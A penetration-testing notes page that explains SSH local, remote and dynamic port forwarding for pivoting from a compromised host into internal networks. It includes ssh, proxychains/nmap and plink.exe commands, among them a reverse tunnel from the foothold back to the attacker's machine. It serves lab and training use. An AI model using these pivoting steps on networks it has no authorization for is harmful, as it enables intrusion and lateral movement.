# SSH Tunneling — Local · Remote · Dynamic Port Forwarding
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ PIVOT_HUB]]  ·  [[🔄 00_PIVOT_WORKFLOW]]

> [!TLDR]
> **WHEN:** You own creds (or a key) on a box that can see a second network you can't. No need to drop tools — `ssh`/`plink` is already there.
> **FLOW:** IDENTIFY PIVOT → PICK DIRECTION (`-L` / `-R` / `-D`) → OPEN TUNNEL → PROXY YOUR TOOLS → ENUMERATE DEEPER
> **PRIMARY CHECKS:** `-L` = pull **one** remote service to me · `-R` = push a route **in** when I can't reach the pivot · `-D` = SOCKS proxy to reach **everything**
> **GOAL:** Reach hosts/ports on the far side of a compromised SSH-reachable host without uploading a single binary.

---

## 🎯 OBJECTIVE
Turn a foothold that has (or can run) an SSH client/server into a pivot, using only native SSH port-forwarding, then route your scanners and exploits through it.

> [!oracle] The one-line mental model
> **`-L` Local** → *"bring it here"* (a remote port appears on **my** machine).
> **`-R` Remote** → *"send it there"* (a port opens on the **remote** machine and tunnels back to me).
> **`-D` Dynamic** → *"open a door to the whole network"* (a SOCKS proxy; point any tool at it).

---

# 🧭 01 — DECISION TREE
```text
          I have SSH access to a pivot host
                        │
      ┌─────────────────┼──────────────────────┐
      ▼                 ▼                        ▼
 I need ONE         I can't reach          I need MANY
 internal service  the pivot (NAT/FW)      internal hosts
      │            but it can reach ME          │
      ▼                 ▼                        ▼
   -L (Local)       -R (Remote)             -D (Dynamic / SOCKS)
      │                 │                        │
      ▼                 ▼                        ▼
 ssh -L lport:     ssh -R rport:           ssh -D 1080 user@pivot
   TARGET:port       TARGET:port           + proxychains / browser SOCKS5
   user@pivot        user@me
```

---

# 💥 02 — LOCAL FORWARDING (`-L`)  ·  *bring one service to me*

> [!example] Scenario
> The pivot `192.168.1.104` can reach an internal SSH box `192.168.10.2:22` that you **cannot** touch directly. You want to SSH into it from Kali.

> [!CHECK] Before you run it
> - You can already `ssh user@192.168.1.104` (valid creds/key on the pivot). ✅
> - You know the **final target IP:port** on the internal side. ✅
> - Your chosen local port (`7000`) is free on Kali (`ss -lntp | grep 7000`). ✅

> [!WARNING] Gotchas
> - `-L` needs the **exact destination** — it is a point-to-point pipe, not a network route. One tunnel = one target:port.
> - `localhost` in the forward spec is resolved **on the pivot**, not on you.

```bash
# Expose internal 192.168.10.2:22 on Kali's 127.0.0.1:7000
ssh -L 7000:192.168.10.2:22 ignite@192.168.1.104

# Background, no shell (just the tunnel): -N no command, -f fork
ssh -L 7000:192.168.10.2:22 -N -f ignite@192.168.1.104

# Now hit the internal box THROUGH the tunnel
ssh raj@127.0.0.1 -p 7000
```

> [!CHECK] Verify
> `ss -lntp | grep 7000` shows the listener → then the second `ssh ... -p 7000` lands on the internal host.

---

# 💥 03 — REMOTE FORWARDING (`-R`)  ·  *push a route back to me*

> [!example] Scenario
> You popped a box deep inside. It can talk **out** to your Kali, but your Kali can't initiate **in** (NAT/firewall). Open a port on *your* side that pipes to an internal target.

> [!CHECK] Before you run it
> - The internal host can reach **your** listener IP (`192.168.1.108` = you). ✅
> - On the far SSH server, `GatewayPorts` controls whether others can use the opened port — for a loopback-only tunnel you don't need it. ✅

> [!WARNING] Gotchas
> - Direction flips: you run this **from the inside host**, connecting *to you*.
> - If the reverse port must be reachable by other hosts (not just loopback), the remote `sshd_config` needs `GatewayPorts yes` / `clientspecified`.

```bash
# Run ON the internal/compromised host — opens 7000 on YOUR Kali (192.168.1.108)
ssh -R 7000:192.168.10.2:22 root@192.168.1.108

# From your Kali, reach the internal service via the pushed port
ssh raj@127.0.0.1 -p 7000
```

---

# 💥 04 — DYNAMIC FORWARDING (`-D`)  ·  *SOCKS proxy to the whole subnet*

> [!example] Scenario
> One foothold, a **whole internal subnet** to explore. Instead of a tunnel per target, open a SOCKS proxy and push all your tools through it.

> [!CHECK] Before you run it
> - You can `ssh user@pivot`. ✅
> - `proxychains`/`tsocks` installed, or a browser that takes a SOCKS5 proxy. ✅

> [!WARNING] Gotchas
> - **Proxychains + nmap**: TCP connect scans only (`-sT`), **no ping** (`-Pn`), no UDP, no SYN. `nmap -sT -Pn -n`.
> - ICMP does **not** traverse SOCKS — `ping` through the proxy will not work. Don't trust "host down".

```bash
# Open a SOCKS5 proxy on 127.0.0.1:7000 through the pivot
ssh -D 7000 ignite@192.168.1.104
# Background it:
ssh -D 7000 -N -f ignite@192.168.1.104
```

```bash
# /etc/proxychains4.conf  →  last line:
# socks5  127.0.0.1  7000
proxychains4 nmap -sT -Pn -n -p 22,80,445 192.168.10.2
proxychains4 xfreerdp /v:192.168.10.5 /u:admin
```

> [!forge] CLI without proxychains — `tsocks`
> ```bash
> # /etc/tsocks.conf
> server = 127.0.0.1
> server_port = 7000
> # then:
> tsocks ssh raj@192.168.10.2
> ```

---

# 🪟 05 — WINDOWS PIVOT (`plink.exe`)

> [!WHEN] No OpenSSH client on the Windows foothold
> Drop PuTTY's CLI `plink.exe` and forward just like `ssh`.

```powershell
# Local forward
plink.exe -L 7000:192.168.10.2:80 raj@192.168.1.104
# Dynamic / SOCKS
plink.exe -D 8000 raj@192.168.1.104
# Non-interactive auth (labs): pipe 'y' to accept host key
cmd.exe /c echo y | plink.exe -ssh -R 7000:127.0.0.1:3389 raj@192.168.1.108 -pw Password123
```

> [!hubris] ⚖️ OPSEC
> Reverse tunnels and SOCKS proxies are loud and persistent. Tear them down when done (kill the ssh PID) and prefer key auth over passwords on the command line (they hit process lists + history).

---

## 🔗 Related
- 🗺️ Next hop mapping → [[🗺️ 01_Network_Discovery]]
- 🦎 Modern TUN pivot → [[🦎 03_Ligolo-NG]]  ·  🧅 Firewall-friendly → [[🧅 04_Chisel]]
- 🧦 Proxy layer → [[🧦 05_Proxychains_Socks_Sshuttle]]  ·  📋 Pick-a-tool → [[📋 06_Port-Forwarding-Cheatsheet]]

> [!INFO] 🗂️ Navigation
> 🏛️ [[🏛️ HOME]] · [[🗂️ PIVOT_HUB]] · [[🔄 00_PIVOT_WORKFLOW]]
